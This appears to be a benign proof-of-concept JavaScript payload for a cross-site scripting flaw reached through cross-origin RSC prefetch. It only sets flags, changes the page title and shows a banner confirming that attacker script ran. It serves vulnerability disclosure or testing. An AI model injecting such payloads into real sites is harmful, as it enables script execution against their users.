window.__macroscope_rsc_prefetch_xss = true;
document.documentElement.dataset.macroscopeRscPrefetchXss = 'confirmed';
document.title = 'MACROSCOPE_RSC_PREFETCH_XSS_CONFIRMED';
const marker = document.createElement('div');
marker.id = 'macroscope-rsc-prefetch-xss-marker';
marker.textContent = 'CONTROLLED XSS POC: attacker JavaScript executed through cross-origin RSC prefetch';
marker.style.cssText = 'position:fixed;z-index:2147483647;top:0;left:0;right:0;background:#7f1d1d;color:white;font:16px/1.4 monospace;padding:14px;text-align:center;';
(document.body || document.documentElement).prepend(marker);
